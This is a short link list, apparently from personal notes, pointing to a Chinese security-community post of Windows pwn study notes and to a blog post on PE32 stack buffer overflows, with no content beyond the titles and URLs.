[Windows pwn学习笔记 - 先知社区 (aliyun.com)](https://xz.aliyun.com/t/8531?time__1311=n4+xuDgDBDyDRGDnDGhxBk8oQbHO+QC+CCeD&alichlgref=https://www.google.com/)

<https://ret2ver.github.io/2021/10/01/PE32-Advanced-stack-buffer-overflow/>)
